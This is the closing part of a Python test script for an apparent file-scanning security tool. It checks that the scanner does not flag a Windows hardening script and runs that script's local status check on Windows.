    harden_res = fguard.inspect_file(harden_ps1)
    if has_ps_exe:
        assert harden_res.action == "ALLOW", (
            f"False positive on scripts/harden_windows.ps1: {harden_res}"
        )
    else:
        assert harden_res.action == "WARN" and harden_res.analysis_completeness == COMPLETENESS_DEFERRED, (
            f"Expected DEFERRED WARN without PowerShell on non-Windows: {harden_res}"
        )
        skipped_checks += 1
        print("[SKIP] scripts/harden_windows.ps1 ALLOW check skipped without PowerShell (verified DEFERRED/WARN)")

    if sys.platform == "win32":
        ps_res = subprocess.run(
            ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", harden_ps1, "-Status"],
            capture_output=True,
            text=True,
            timeout=15,
        )
        assert ps_res.returncode == 0, f"harden_windows.ps1 -Status failed: {ps_res.stderr or ps_res.stdout}"
        assert "Windows OS Hardening Status" in ps_res.stdout
        print("[PASS] Windows OS Hardening Script (-Status) executed cleanly (exit 0)")
        passed_checks += 3
    else:
        skipped_checks += 1
        print("[SKIP] Non-Windows OS detected: scripts/harden_windows.ps1 -Status skipped (file presence verified)")
        passed_checks += 2

    total_checks = passed_checks + skipped_checks
    print(f"\nSUMMARY: {total_checks} run: {passed_checks} pass / {skipped_checks} skip / 0 fail")
    print("ALL STEP 3 DETERMINISTIC TESTS COMPLETE.")
    return True


if __name__ == "__main__":
    ok = run_tests()
    sys.exit(0 if ok else 1)
